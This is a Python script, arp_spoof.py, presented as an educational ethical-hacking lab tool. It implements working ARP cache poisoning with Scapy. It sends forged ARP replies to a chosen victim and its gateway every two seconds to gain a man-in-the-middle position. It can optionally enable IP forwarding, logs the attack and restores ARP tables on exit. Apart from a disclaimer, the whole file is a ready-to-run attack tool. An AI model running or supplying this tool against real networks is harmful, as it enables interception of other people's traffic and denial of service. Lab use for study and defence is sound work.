
#!/usr/bin/env python3
"""
arp_spoof.py — ARP spoofing tool for ethical hacking lab
FOR EDUCATIONAL USE ONLY - Use only in isolated lab environments

This file implements ARP cache poisoning using Scapy to establish a MitM position.
Combines the skeleton structure with efficient packet crafting implementation.
"""

import argparse
import logging
import signal
import sys
import subprocess
import time
import os
from datetime import datetime
from scapy.all import ARP, Ether, srp, sendp, get_if_hwaddr, conf

log = logging.getLogger("arp_spoof")

# Global variables for cleanup
victim_mac = None
gateway_mac = None
attacker_mac = None
spoofing_active = False

def setup_evidence_directories():
    """Create required directories for lab evidence"""
    directories = ['pcap_files', 'evidence']
    for directory in directories:
        os.makedirs(directory, exist_ok=True)
    
    # Create timestamp for this session
    timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
    return timestamp

def capture_arp_table(filename, description=""):
    """Capture current ARP table for evidence"""
    try:
        result = subprocess.run(['arp', '-a'], capture_output=True, text=True)
        with open(f"evidence/{filename}", 'w') as f:
            f.write(f"# ARP Table {description}\n")
            f.write(f"# Captured at: {datetime.now()}\n")
            f.write(f"# Command: arp -a\n\n")
            f.write(result.stdout)
        log.info(f"ARP table saved to evidence/{filename}")
    except Exception as e:
        log.error(f"Failed to capture ARP table: {e}")

def get_mac(ip, interface):
    """Get MAC address for given IP using ARP request"""
    try:
        log.debug(f"Resolving MAC for {ip}")
        arp_request = ARP(pdst=ip)
        broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
        arp_packet = broadcast / arp_request
        answered_list = srp(arp_packet, timeout=2, verbose=False, iface=interface)[0]
        
        if answered_list:
            mac = answered_list[0][1].hwsrc
            log.info(f"Resolved {ip} -> {mac}")
            return mac
        else:
            log.error(f"Could not resolve MAC address for {ip}")
            return None
    except Exception as e:
        log.error(f"Error getting MAC for {ip}: {e}")
        return None

def craft_arp_spoof_packets(victim_ip, gateway_ip, victim_mac, gateway_mac, interface):
    """Craft ARP spoofing packets with proper Ethernet headers"""
    global attacker_mac
    
    # Tell victim that we are the gateway
    victim_packet = Ether(dst=victim_mac, src=attacker_mac) / \
                   ARP(op=2, pdst=victim_ip, hwdst=victim_mac,
                       psrc=gateway_ip, hwsrc=attacker_mac)
    
    # Tell gateway that we are the victim  
    gateway_packet = Ether(dst=gateway_mac, src=attacker_mac) / \
                    ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac,
                        psrc=victim_ip, hwsrc=attacker_mac)
    
    return victim_packet, gateway_packet

def send_arp_spoof_packets(victim_packet, gateway_packet, interface, verbose=False):
    """Send ARP spoofing packets"""
    try:
        sendp(victim_packet, verbose=False, iface=interface)
        sendp(gateway_packet, verbose=False, iface=interface)
        
        if verbose:
            log.debug("ARP spoofing packets sent successfully")
    except Exception as e:
        log.error(f"Error sending ARP spoof packets: {e}")

def enable_ip_forward(enable: bool):
    """Enable or disable IP forwarding"""
    val = "1" if enable else "0"
    try:
        result = subprocess.run(["sudo", "sysctl", "-w", f"net.ipv4.ip_forward={val}"], 
                               capture_output=True, text=True, check=False)
        if result.returncode == 0:
            status = "enabled" if enable else "disabled"
            log.info(f"IP forwarding {status}")
        else:
            log.error(f"Failed to set IP forwarding: {result.stderr}")
    except Exception as e:
        log.error(f"Error setting IP forwarding: {e}")

def restore_network_state(victim_ip, gateway_ip, interface):
    """Restore original ARP entries"""
    global victim_mac, gateway_mac, spoofing_active
    
    log.info("Restoring network state...")
    spoofing_active = False
    
    if victim_mac and gateway_mac:
        log.info("Restoring ARP tables...")
        
        # Restore victim's ARP table
        victim_restore = Ether(dst=victim_mac, src=gateway_mac) / \
                        ARP(op=2, pdst=victim_ip, hwdst=victim_mac,
                            psrc=gateway_ip, hwsrc=gateway_mac)
        
        # Restore gateway's ARP table
        gateway_restore = Ether(dst=gateway_mac, src=victim_mac) / \
                         ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac,
                             psrc=victim_ip, hwsrc=victim_mac)
        
        # Send multiple times for reliability
        for _ in range(5):
            sendp(victim_restore, verbose=False, iface=interface)
            sendp(gateway_restore, verbose=False, iface=interface)
            time.sleep(0.1)
        
        log.info("ARP tables restored")
        
        # Capture ARP table after restoration for evidence
        capture_arp_table("arp_table_after_restore.txt", "after restoration")

def run_spoof_loop(victim_ip, gateway_ip, interface, verbose=False):
    """
    Main ARP spoofing loop - implements the actual attack
    """
    global victim_mac, gateway_mac, attacker_mac, spoofing_active
    
    log.info("Starting ARP spoofing attack...")
    log.info(f"Victim: {victim_ip}, Gateway: {gateway_ip}, Interface: {interface}")
    
    # Setup evidence collection
    timestamp = setup_evidence_directories()
    
    # Capture initial ARP table
    capture_arp_table("arp_table_before_attack.txt", "before ARP spoofing attack")
    
    # Get our MAC address
    attacker_mac = get_if_hwaddr(interface)
    log.info(f"Attacker MAC: {attacker_mac}")
    
    # Log attack details
    with open(f"evidence/arp_attack_log_{timestamp}.txt", 'w') as f:
        f.write(f"# ARP Spoofing Attack Log\n")
        f.write(f"# Started: {datetime.now()}\n")
        f.write(f"# Victim IP: {victim_ip}\n")
        f.write(f"# Gateway IP: {gateway_ip}\n")
        f.write(f"# Interface: {interface}\n")
        f.write(f"# Attacker MAC: {attacker_mac}\n\n")
    
    # Resolve target MAC addresses
    log.info("Resolving target MAC addresses...")
    victim_mac = get_mac(victim_ip, interface)
    gateway_mac = get_mac(gateway_ip, interface)
    
    if not victim_mac or not gateway_mac:
        log.error("Could not resolve required MAC addresses")
        return
    
    log.info(f"Victim MAC: {victim_mac}")
    log.info(f"Gateway MAC: {gateway_mac}")
    
    # Update log with resolved MACs
    with open(f"evidence/arp_attack_log_{timestamp}.txt", 'a') as f:
        f.write(f"# Victim MAC: {victim_mac}\n")
        f.write(f"# Gateway MAC: {gateway_mac}\n\n")
        f.write("# Attack timeline:\n")
    
    # Capture ARP table after getting MACs but before spoofing
    capture_arp_table("arp_table_after_mac_resolution.txt", "after MAC resolution")
    
    # Pre-craft packets for efficiency
    victim_packet, gateway_packet = craft_arp_spoof_packets(
        victim_ip, gateway_ip, victim_mac, gateway_mac, interface)
    
    log.info("ARP spoofing active. Press Ctrl+C to stop and restore network.")
    log.info(f"Monitor traffic with: sudo tcpdump -i {interface} -w pcap_files/arp_attack_{timestamp}.pcap")
    log.info(f"Evidence files being saved to: evidence/")
    
    spoofing_active = True
    spoof_count = 0
    
    try:
        while spoofing_active:
            send_arp_spoof_packets(victim_packet, gateway_packet, interface, verbose)
            spoof_count += 1
            
            # Log periodic updates
            if spoof_count % 30 == 0:  # Every 60 seconds (30 * 2sec intervals)
                with open(f"evidence/arp_attack_log_{timestamp}.txt", 'a') as f:
                    f.write(f"[{datetime.now()}] Sent {spoof_count} ARP spoofing rounds\n")
                log.info(f"ARP spoofing active - sent {spoof_count} rounds")
            
            time.sleep(2)  # Send spoofed packets every 2 seconds
            
    except KeyboardInterrupt:
        log.info("Interrupted by user")
    
    # Final log entry
    with open(f"evidence/arp_attack_log_{timestamp}.txt", 'a') as f:
        f.write(f"\n# Attack ended: {datetime.now()}\n")
        f.write(f"# Total spoofing rounds: {spoof_count}\n")

def main():
    parser = argparse.ArgumentParser(description="ARP spoofing tool for ethical hacking lab")
    parser.add_argument("victim", help="Victim IP address")
    parser.add_argument("gateway", help="Gateway IP address") 
    parser.add_argument("-i", "--interface", required=True, help="Interface to use")
    parser.add_argument("--enable-forward", action="store_true", help="Enable IP forwarding while running")
    parser.add_argument("-v", "--verbose", action="store_true", help="Enable verbose output")
    args = parser.parse_args()

    # Setup logging
    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format='[%(levelname)s] %(message)s'
    )
    
    log.info("=== ARP Spoofing Tool - Ethical Hacking Lab ===")
    log.info("FOR EDUCATIONAL USE ONLY - Use in isolated lab environment")

    # Check root privileges
    if os.geteuid() != 0:
        log.error("This script must be run as root/administrator")
        log.error("Use: sudo python3 arp_spoof.py <victim_ip> <gateway_ip> -i <interface>")
        sys.exit(1)

    # Setup graceful cleanup
    def _cleanup(signum, frame):
        log.info("Signal received, cleaning up...")
        restore_network_state(args.victim, args.gateway, args.interface)
        enable_ip_forward(False)
        log.info("Cleanup complete. Exiting.")
        sys.exit(0)
        
    signal.signal(signal.SIGINT, _cleanup)
    signal.signal(signal.SIGTERM, _cleanup)

    # Optionally enable IP forwarding
    if args.enable_forward:
        log.info("Enabling IP forwarding (transparent proxy mode)")
        enable_ip_forward(True)
    else:
        log.info("IP forwarding not enabled - traffic will be dropped")

    try:
        # Run the spoofing loop
        run_spoof_loop(args.victim, args.gateway, args.interface, args.verbose)
    except Exception as e:
        log.error(f"Unexpected error: {e}")
    finally:
        # Ensure cleanup happens
        restore_network_state(args.victim, args.gateway, args.interface)
        if args.enable_forward:
            enable_ip_forward(False)

if __name__ == "__main__":
    main()
